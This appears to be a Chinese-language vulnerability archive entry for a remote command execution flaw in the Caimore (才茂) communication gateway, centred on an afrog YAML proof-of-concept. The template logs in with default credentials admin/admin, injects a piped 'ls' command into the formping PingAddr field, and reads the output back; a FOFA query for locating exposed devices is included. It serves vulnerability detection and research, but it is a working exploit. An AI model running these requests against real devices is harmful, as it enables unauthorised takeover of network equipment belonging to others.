---
title: 'carmore-gateway-rce: 才茂通信网关formping 远程命令执行'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 才茂通信网关
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/carmore-gateway-rce.yaml
biupoc_url: https://poc.biu.life/ti/sairKJer2sRE9RKXbZxhFrlXLsqI1sTtLKYKWClWLY_rFnvtjk76kr5Cxvqm7H_o1els6poK0wimvOV4Hj8V9H49C4qQUVpqycR7Pb6JOBpIuEEos4RKV3y8Y1BT
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E6%89%8D%E8%8C%82%E9%80%9A%E4%BF%A1-%E7%BD%91%E5%85%B3-formping-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.ctfiot.com/126482.html
- https://cve.imfht.com/poc_detail/eda1fb552bc5d467631b8e70c838911372317218
- https://cn-sec.com/archives/tag/formping
---

# carmore-gateway-rce: 才茂通信网关formping 远程命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sairKJer2sRE9RKXbZxhFrlXLsqI1sTtLKYKWClWLY_rFnvtjk76kr5Cxvqm7H_o1els6poK0wimvOV4Hj8V9H49C4qQUVpqycR7Pb6JOBpIuEEos4RKV3y8Y1BT) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：才茂通信网关
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

才茂通信网关 formping 接口存在远程命令执行漏洞，攻击者通过默认口令 admin/admin 登陆系统后通过命令可以获取服务器权限fofa: app="CAIMORE-Gateway"

## PoC

```yaml
id: carmore-gateway-rce

info:
  name: 才茂通信网关formping 远程命令执行
  author: zan8in
  severity: high
  verified: true
  description: |-
    才茂通信网关 formping 接口存在远程命令执行漏洞，攻击者通过默认口令 admin/admin 登陆系统后通过命令可以获取服务器权限
    fofa: app="CAIMORE-Gateway"
  tags: carmore-gateway,rce
  created: 2025/08/15

rules:
  r0:
    request:
      method: POST
      path: /goform/formping
      headers:
        Authorization: Basic YWRtaW46YWRtaW4=
      body: |
        PingAddr=www.baidu.com%7Cls&PingPackNumb=1&PingMsg=
    expression: response.status == 200 && response.body.bcontains(b'window.parent.ialert')
  r1:
    request:
      method: GET
      path: /pingmessages
      headers:
        Authorization: Basic YWRtaW46YWRtaW4=
    expression: response.status == 200 && response.body.bcontains(b'var')&& response.body.bcontains(b'usr') && response.body.bcontains(b'tmp') && response.body.bcontains(b'sbin')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_carmore-gateway-rce-才茂通信网关formping-远程命令执行.yaml`](../../pocs/2025/2025_carmore-gateway-rce-才茂通信网关formping-远程命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/carmore-gateway-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E6%89%8D%E8%8C%82%E9%80%9A%E4%BF%A1-%E7%BD%91%E5%85%B3-formping-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.ctfiot.com/126482.html
- https://cve.imfht.com/poc_detail/eda1fb552bc5d467631b8e70c838911372317218
- https://cn-sec.com/archives/tag/formping
